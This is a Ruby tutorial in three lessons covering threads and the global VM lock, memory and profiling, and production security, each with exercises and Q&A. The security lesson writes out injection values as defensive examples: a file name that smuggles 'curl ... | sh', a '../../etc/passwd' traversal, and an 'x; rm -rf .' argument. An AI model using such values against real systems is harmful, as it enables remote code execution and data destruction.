---
title: Concurrency, speed and safety
level: advanced
---

## Threads and the global lock
A script calls 20 services, and each needs half a second. One after another that takes ten seconds, and nearly all of it is waiting. With **threads**, several parts of a program make progress at the same time. But Ruby has a special rule that decides when threads help, and every senior interview asks about it.

```ruby
def fetch(name)
  sleep 0.05
  "#{name} done"
end

started = Process.clock_gettime(Process::CLOCK_MONOTONIC)
threads = %w[a b c d].map { |name| Thread.new { fetch(name) } }
puts threads.map(&:value).inspect
seconds = Process.clock_gettime(Process::CLOCK_MONOTONIC) - started
puts seconds < 0.15 ? "at the same time" : "one after another"
```

Output:
```text
["a done", "b done", "c done", "d done"]
at the same time
```

`Thread.new` starts a block in a new thread. `value` waits for its end and gives the result of the block. `join` only waits. If the main program ends, all other threads are stopped, so always wait for them.

### The global VM lock

The standard Ruby, called CRuby, has a **global VM lock**, the GVL. Only the thread that holds it can run Ruby code. So two threads never calculate at the same time, even with eight processor cores. But a thread gives the lock back while it waits for the network, a file, a database or `sleep`. That is why the four calls above overlapped.

| Work | Threads in CRuby |
|---|---|
| waiting for services, databases, files | help a lot |
| calculating in Ruby | do not help |
| calculating in several processes | uses all cores |

JRuby and TruffleRuby have no such lock. There, threads calculate in parallel.

### The lock does not protect your data

Ruby may switch threads almost anywhere, also in the middle of `count += 1`, which reads, adds and writes. Here the gap is made visible:

```ruby
count = 0
threads = 10.times.map do
  Thread.new do
    current = count
    sleep 0.001
    count = current + 1
  end
end
threads.each(&:join)
puts count < 10

count = 0
lock = Mutex.new
threads = 10.times.map do
  Thread.new do
    lock.synchronize do
      current = count
      sleep 0.001
      count = current + 1
    end
  end
end
threads.each(&:join)
puts count
```

Output:
```text
true
10
```

A **mutex** lets one thread at a time into the block. Use it wherever threads change shared data. Better still, share nothing: let each thread return its result, and combine the results at the end. A typical hidden case is `@client ||= Client.new` in an object that several threads use.

Hold a mutex only briefly, and never call another service inside. Two threads that take two locks in different order wait for each other forever. This is a **deadlock**.

### Queues and worker pools

A thread per task is fine for 20 tasks and bad for 20,000. Use a fixed number of workers and a `Queue`, which is safe for threads:

```ruby
jobs = Queue.new
(1..6).each { |n| jobs << n }
jobs.close

results = Queue.new
workers = 3.times.map do
  Thread.new do
    while (n = jobs.pop)
      results << n * n
    end
  end
end
workers.each(&:join)
puts Array.new(results.size) { results.pop }.sort.inspect
```

Output:
```text
[1, 4, 9, 16, 25, 36]
```

`pop` waits for an item, and it returns nil when the queue is closed and empty. `SizedQueue` also makes the producer wait when too much has piled up. For real projects, the gem `concurrent-ruby` offers tested pools and futures.

### Errors and timeouts

An exception in a thread ends that thread. It shows up again when you call `join` or `value`. Every network call needs a timeout in the client itself, such as `open_timeout` and `read_timeout`. Avoid `Timeout.timeout`, since it interrupts the code at any point and can leave a connection in a broken state.

### Processes, fibers and ractors

- **Processes** have separate memory and separate locks. `fork` copies the current process. Web servers use several processes for all cores.
- **Fibers** are light and take turns on purpose. With a fiber scheduler, such as the one in the gem `async`, one thread can wait for thousands of connections.
- **Ractors** run Ruby code in parallel inside one process, but may share only objects that cannot change. They are still marked as experimental, so check the state in your version.

### Exercise

You must download 500 files and then resize 500 large pictures with Ruby code. Which tool do you choose for each half, and why?

### Solution

Downloading is waiting, so a pool of about 10 to 20 threads with a queue works well. More threads would mostly trouble the server on the other side. Resizing is calculation, so threads would take turns under the lock. Use one process per core, or call a library or program written in C, which can work outside the lock.

### Key points

- CRuby runs Ruby code in one thread at a time, but waiting threads give the lock back.
- Threads help with waiting, and processes help with calculation.
- The global lock does not make your code safe. Protect shared data with a mutex or share nothing.
- Use a fixed pool of workers with a queue.

### Questions

Question: Ruby has a global lock. Why do threads still speed up a program that calls web services?
Answer: A thread releases the lock while it waits for the network, so other threads run in the meantime. The waiting times overlap. Only work that calculates in Ruby itself does not gain from threads.

Question: Does the global VM lock make count += 1 safe?
Answer: No. It consists of reading, adding and writing, and Ruby can switch threads between these steps, so updates can be lost. Use a Mutex, or let threads return values and add them at the end.

Question: How would you use all cores of a server with Ruby?
Answer: Run several processes, because each has its own lock. Web servers such as Puma do this with workers, and job systems with several processes. In each process, a few threads use the waiting time.

## Memory, garbage collection and fast code
Ruby is made for productive developers, and usually it is fast enough. When it is not, guessing does not help. This lesson shows how Ruby uses memory, how to measure, and which changes bring something.

### Objects and the garbage collector

Every string, array and object lives in the **heap**, the memory that Ruby manages. Small integers, symbols, `nil`, `true` and `false` need no heap space. When space runs out, the **garbage collector** finds objects that nobody can reach any more and reuses their place. Ruby's collector works by **generations**: most objects die young, so it looks at the young ones often and at the old ones seldom.

This leads to the first rule of fast Ruby: **create fewer objects**. Counting them is easy:

```ruby
def allocations
  GC.disable
  before = GC.stat(:total_allocated_objects)
  yield
  GC.stat(:total_allocated_objects) - before
ensure
  GC.enable
end

words = Array.new(1000, "tea")
plus = allocations { text = ""; words.each { |w| text += w } }
append = allocations { text = +""; words.each { |w| text << w } }
puts plus > 900, append < 50
```

Output:
```text
true
true
```

`text += w` makes a new and longer string in each round and copies everything again. `<<` changes one string. For joining, `words.join` is best.

### Measure

For small comparisons use the gem `benchmark-ips`, which reports how often a block runs per second. For a whole program use a **profiler**, such as `stackprof` or `vernier`: it looks many times per second at what the program is doing, and shows where the time goes. `memory_profiler` shows which lines create the most objects.

```ruby
require "benchmark"

list = (1..2000).to_a
set = list.to_h { |n| [n, true] }
slow = Benchmark.realtime { 2000.times { |n| list.include?(n) } }
fast = Benchmark.realtime { 2000.times { |n| set.key?(n) } }
puts slow > fast * 5
```

Output:
```text
true
```

`include?` on an array looks at every item. A hash or a `Set` finds the item at once. Such changes of the **data structure** bring much more than changes of syntax.

| Instead of | Use |
|---|---|
| `array.include?` in a loop | a `Set` or hash |
| `text += part` | `text << part` or `join` |
| `File.read(big).split("\n")` | `File.foreach(big)` |
| `select { }.first` | `find { }` |
| `map { }.flatten` | `flat_map { }` |
| `sort_by { }.first` | `min_by { }` |
| one query per item | one query for all |

### YJIT

**YJIT** compiles often used methods to machine code while the program runs. Switch it on with `ruby --yjit`, the environment variable `RUBY_YJIT_ENABLE=1` or `RubyVM::YJIT.enable` in the code. It needs more memory and often makes real applications noticeably faster without any change in the code. New Rails applications enable it by default. Scripts that end after a second gain nothing, because the compiler needs time to warm up.

### Memory that only grows

In a web server or a job worker, look for these causes:

- an array or hash in a constant or class variable that is never emptied
- `@cache ||= {}` in an object that lives as long as the process
- closures stored in a list, which keep everything alive that they can see
- symbols or method names made from user input in old code

Growth is not always a leak. The heap grows with the largest request and rarely shrinks, and many threads can break the memory into small pieces. For the second problem, many teams use the memory allocator **jemalloc** or set `MALLOC_ARENA_MAX=2`. If memory reaches a stable level after some hours, it is no leak. To find a real one, compare two dumps from `ObjectSpace.dump_all`, or use a leak tool in your monitoring.

### Copy on write

When a server process loads the application and then forks its workers, all share the same memory until somebody writes. This saves a lot. Ruby's `Process.warmup` prepares the heap for this after loading, and servers call it for you.

### Exercise

This code is slow for 50,000 orders. Name the problem and write a better version: `orders.map { |o| customers.find { |c| c[:id] == o[:customer_id] }[:name] }`.

### Solution

For each order, `find` goes through the customers from the start. The work grows with orders times customers. Build an index first:

```ruby
customers = [{ id: 1, name: "Mina" }, { id: 2, name: "Omar" }]
orders = [{ id: 7, customer_id: 2 }, { id: 8, customer_id: 1 }]

by_id = customers.to_h { |customer| [customer[:id], customer] }
puts orders.map { |order| by_id.fetch(order[:customer_id])[:name] }.inspect
```

Output:
```text
["Omar", "Mina"]
```

Now each customer is visited once, and each order needs one lookup. `fetch` also reports an unknown customer clearly.

### Key points

- Fewer objects mean less work for the garbage collector.
- Profile first, then change the data structure, then the details.
- YJIT is an easy gain for long-running programs.
- Growing memory often comes from caches without a limit, and a stable high level is no leak.

### Questions

Question: Why is text << part better than text += part in a loop?
Answer: += builds a new string each time and copies the old content, so the work grows quickly and many objects must be collected. << changes the same string. For a finished list of parts, join is the simplest.

Question: How do you find out why a Ruby program is slow?
Answer: Use a sampling profiler on realistic data to see which methods take the time. Check for queries or calls in loops and for searches in arrays. Change one thing, measure again, and stop when the goal is reached.

Question: The memory of a worker rises for two hours and then stays level. Is it a leak?
Answer: Probably not. The heap grows until it fits the largest work, and fragmentation adds to that. A leak grows without end. If the level is too high, reduce the objects per job, use another allocator or limit the threads.

## Security and running Ruby in production
A Ruby program that works on your machine still has to survive hostile input, broken networks and restarts. This lesson collects the risks that are special to Ruby and the habits that keep a service running.

### Dangerous methods

Ruby is flexible, and with text from outside some methods give away more than you think:

| Method | Danger | Instead |
|---|---|---|
| `eval`, `instance_eval(text)` | runs any code | a hash of allowed actions |
| `send(params[:x])` | calls any method, such as `exit` | a fixed list and `public_send` |
| `Marshal.load` | creates any object, can lead to running code | JSON |
| `YAML.unsafe_load` | the same | `YAML.safe_load` |
| `Kernel#open(text)` | a name that starts with a pipe character ran a command in many versions | `File.open`, or an HTTP client |
| `system("cmd #{x}")`, a command in backticks | the shell reads the text | `system("cmd", x)`, `Open3.capture3("cmd", x)` |
| `/^...$/` for checks | matches one line only | `/\A...\z/` |

```ruby
ACTIONS = {
  "upper" => ->(text) { text.upcase },
  "count" => ->(text) { text.length }
}.freeze

def run(action, text)
  ACTIONS.fetch(action) { return "unknown action" }.call(text)
end

puts run("upper", "tea"), run("count", "tea"), run("exit", "tea")
```

Output:
```text
TEA
3
unknown action
```

The hash of actions is the safe way to let a visitor choose what happens. Nothing outside the list can be reached.

### Files and paths

```ruby
def safe_path(folder, name)
  full = File.expand_path(name, folder)
  raise ArgumentError, "bad path" unless full.start_with?("#{folder}/")

  full
end

puts safe_path("/srv/files", "a/report.pdf")
begin
  safe_path("/srv/files", "../../etc/passwd")
rescue ArgumentError => error
  puts error.message
end
```

Output:
```text
/srv/files/a/report.pdf
bad path
```

`expand_path` resolves the `..` parts, and then the start is compared, with the slash. Without the slash, a folder such as `/srv/files-old` would pass. If symbolic links are possible, use `File.realpath` on the existing file.

### Random values and secrets

`SecureRandom.hex(16)` and `SecureRandom.urlsafe_base64` make tokens. `rand` can be predicted. For passwords, use a slow hash from the gem `bcrypt` or `argon2`. Compare secrets with `OpenSSL.fixed_length_secure_compare` or a similar function, not with `==`, because the time that `==` needs tells an attacker how much was right. Read secrets with `ENV.fetch("API_KEY")`, so a missing one stops the program at the start and not in the middle of the night.

### Dependencies

`bundle audit` compares your lock file with known problems. Set the source to one place in the Gemfile, look at new gems before you add them, and keep Ruby itself up to date. Each version gets fixes for about three years.

### Run a service

- **Start and stop.** The system sends `SIGTERM` when it wants the program to end. Finish the current work, then leave:

```ruby
stopping = false
Signal.trap("TERM") { stopping = true }

3.times do |n|
  break if stopping

  puts "job #{n}"
  Process.kill("TERM", Process.pid) && sleep(0.05) if n == 1
end
puts "clean end"
```

Output:
```text
job 0
job 1
clean end
```

Only set a flag in the handler. Many operations, such as taking a mutex, are not allowed there.

- **Log** to the standard output with `Logger`, one event per line, with an id for each request or job. Set `$stdout.sync = true` in containers, or the last lines can be lost when the program is stopped.
- **Timeouts** on every connection, and a limited number of repeated attempts.
- **Report errors** to a service that groups them, with the version of the release.

A container image starts from an official Ruby image of a fixed version, copies `Gemfile` and `Gemfile.lock` first, runs `bundle install`, and then copies the code. So the slow step is reused as long as the gems do not change. Run as a user without root rights, and leave the development gems out.

### Exercise

A tool runs `system("convert #{params[:file]} out.png")`. Explain the attack and write a safe call that also reports a failure.

### Solution

A file name such as `x.jpg; curl example.com/a | sh` runs a second command, because the shell reads the whole text. Pass separate arguments and check the status:

```ruby
require "open3"

def convert(path, program: "convert")
  output, status = Open3.capture2e(program, "--", path, "out.png")
  raise "convert failed: #{output.strip}" unless status.success?

  output
end

puts convert("x; rm -rf .", program: "echo")
```

Output:
```text
-- x; rm -rf . out.png
```

With `echo` as a stand-in you see that the name arrives as one harmless argument. The `--` tells many programs that no options follow, so a name that starts with a dash is not read as one. Check whether your program supports it.

### Key points

- Never pass outside text to `eval`, `send`, `Marshal.load` or a shell string.
- Let users choose from a fixed hash of actions.
- Use `SecureRandom`, a slow password hash and `ENV.fetch`.
- Handle `SIGTERM`, set timeouts and log with ids.

### Questions

Question: Why is Marshal.load dangerous with data from outside?
Answer: Marshal can create objects of any class that is loaded, with any content. An attacker can combine existing classes so that loading or using the object runs code. Use JSON or another plain data format.

Question: How do you let a user choose an operation without using send on the input?
Answer: Keep a hash from allowed names to lambdas or method names, and look the input up with fetch. Unknown names are refused, and private or dangerous methods can never be reached.

Question: What should a Ruby worker do when it receives SIGTERM?
Answer: Stop taking new work, finish or give back the current job, close its connections and exit. The handler should only set a flag, which the main loop checks, because little is allowed inside a signal handler.
